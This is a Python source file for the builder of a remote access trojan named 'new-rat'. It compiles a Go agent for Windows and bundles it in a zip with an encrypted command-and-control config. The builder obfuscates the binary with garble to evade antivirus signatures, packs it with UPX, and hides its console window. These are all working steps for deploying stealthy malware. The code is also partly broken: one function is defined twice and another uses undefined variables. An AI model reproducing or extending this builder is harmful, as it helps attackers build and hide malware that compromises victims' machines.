"""Сборка готового агента: exe + config.json + state.dat в zip."""
import asyncio
import io
import hashlib
import json
import os
import shutil
import subprocess
import zipfile
from pathlib import Path

from . import config, modules as modules_mod

AGENT_DIR = Path(__file__).resolve().parent.parent.parent / "agent"

# должен совпадать с agent/confenc.go
_CONF_SECRET = b"new-rat/conf/v1/7f3a"


def cipher_config(cfg: dict) -> bytes:
    """AES-GCM как в агенте: nonce = sha256(данных)[:12]."""
    raw = json.dumps(cfg, separators=(",", ":")).encode()
    key = hashlib.sha256(_CONF_SECRET).digest()
    nonce = hashlib.sha256(raw).digest()[:12]
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    return nonce + AESGCM(key).encrypt(nonce, raw, None)


class BuildError(Exception):
    pass


_build_lock = asyncio.Lock()


def agent_name() -> str:
    """Имя файла в zip — всегда agent.exe, независимо от OS сборщика."""
    return "agent.exe"


def local_binary() -> Path | None:
    path = config.DATA_DIR / "build" / agent_name()
    return path if path.exists() else None


def _src_mtime() -> float:
    newest = 0.0
    for root, _dirs, files in os.walk(AGENT_DIR):
        if ".git" in root:
            continue
        for f in files:
            if f.endswith((".go", ".mod", ".sum")):
                try:
                    newest = max(newest, (Path(root) / f).stat().st_mtime)
                except OSError:
                    pass
    return newest


async def build_agent() -> Path:
    """Собирает Go-агент с ldflags, кладёт в data/build и возвращает путь.
    garble есть — обфусцируем (сигнатуры Go), нет — обычная сборка."""
    gobin = shutil.which("go")
    if gobin is None:
        existing = local_binary()
        if existing:
            return existing
        raise BuildError("Go не установлен и локальной сборки нет")
    try:
        ver = subprocess.run([gobin, "env", "GOVERSION"], capture_output=True, text=True, timeout=10).stdout.strip()
        parts = ver.lstrip("go").split(".")
        if int(parts[0]) < 1 or (int(parts[0]) == 1 and int(parts[1]) < 22):
            raise BuildError(f"нужен Go 1.22+, установлен {ver}")
    except (ValueError, IndexError, subprocess.SubprocessError):
        pass
    out_dir = config.DATA_DIR / "build"
    out_dir.mkdir(parents=True, exist_ok=True)
    out = out_dir / agent_name()
    stamp = out_dir / "agent.stamp"
    if out.exists() and stamp.exists():
        try:
            if stamp.read_text().strip() == str(config.AGENT_VERSION) and out.stat().st_mtime >= _src_mtime():
                return out  # исходники/версия не менялись
        except OSError:
            pass
    env = dict(os.environ)
    goos = env.get("NEWRAT_GOOS", "windows")
    env.update(GOOS=goos, GOARCH="amd64", CGO_ENABLED="0")
    verflag = "-X github.com/P0leno/new-rat/agent.Version=" + config.AGENT_VERSION
    gui = "" if config.CONSOLE else " -H windowsgui"
    tool = "go"
    args = ["build", "-trimpath", "-buildvcs=false", "-ldflags", "-s -w " + verflag + gui, "-o", str(out), "./cmd/agent"]
    if config.GARBLE and shutil.which("garble"):
        tool = "garble"  # -tiny включает -s -w сам
        args = ["-tiny", "build", "-trimpath", "-buildvcs=false", "-ldflags", verflag + gui, "-o", str(out), "./cmd/agent"]
    proc = await asyncio.create_subprocess_exec(
        tool, *args,
        cwd=str(AGENT_DIR), env=env,
        stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
    )
    try:
        _, err = await asyncio.wait_for(proc.communicate(), timeout=300)
    except asyncio.TimeoutError:
        proc.kill()
        raise BuildError("сборка не уложилась в 5 мин")
    if proc.returncode != 0:
        if tool == "garble":  # garble сломался — откат на обычную сборку
            return await _build_plain(out, env, verflag)
        raise BuildError(err.decode(errors="replace")[-1500:])
    await _maybe_upx(out)
    try:
        stamp.write_text(config.AGENT_VERSION)
    except OSError:
        pass
    return out


async def _maybe_upx(out: Path) -> None:
    """Пожать UPX, если он есть и включён (UPX=0 выключает). Сбой не фатален."""
    if not config.UPX or shutil.which("upx") is None:
        return
    try:
        proc = await asyncio.create_subprocess_exec(
            "upx", "-9", "--best", "--lzma", str(out),
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        await asyncio.wait_for(proc.communicate(), timeout=120)
    except (asyncio.TimeoutError, OSError):
        pass


async def _build_plain(out: Path, env: dict, ldflags: str) -> Path:
    gui = "" if config.CONSOLE else " -H windowsgui"
    proc = await asyncio.create_subprocess_exec(
        "go", "build", "-trimpath", "-buildvcs=false", *console, "-ldflags", "-s -w " + ldflags, "-o", str(out), "./cmd/agent",
        cwd=str(AGENT_DIR), env=env,
        stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
    )
    _, err = await asyncio.wait_for(proc.communicate(), timeout=300)
    if proc.returncode != 0:
        raise BuildError(err.decode(errors="replace")[-1500:])
    await _maybe_upx(out)
    try:
        stamp.write_text(config.AGENT_VERSION)
    except OSError:
        pass
    return out


async def _maybe_upx(out: Path) -> None:
    """Пожать UPX, если он есть и включён (UPX=0 выключает). Сбой не фатален."""
    if not config.UPX or shutil.which("upx") is None:
        return
    try:
        proc = await asyncio.create_subprocess_exec(
            "upx", "-9", "--best", "--lzma", str(out),
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        await asyncio.wait_for(proc.communicate(), timeout=120)
    except (asyncio.TimeoutError, OSError):
        pass


def pack(binary: Path, server_url: str) -> bytes:
    """Кладёт exe, config.json, пустой state.dat и pub-ключ роя в zip в памяти."""
    servers = [s.strip() for s in config.SERVERS if s.strip()]
    cfg = {"server_url": server_url, "secret": config.HOST_SECRET}
    if servers:
        cfg["servers"] = servers
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.write(binary, agent_name())
        zf.writestr("config.dat", cipher_config(cfg))
        zf.writestr("state.dat", json.dumps({"id": ""}))
        zf.writestr("swarm.pub", modules_mod.public_key().hex())
    return buf.getvalue()


async def build_zip(server_url: str | None = None) -> bytes:
    if not config.HOST_SECRET:
        raise BuildError("HOST_SECRET не задан в .env")
    async with _build_lock:  # две сборки в один -o перетирают друг друга
        binary = await build_agent()
        return pack(binary, server_url or config.PUBLIC_URL)
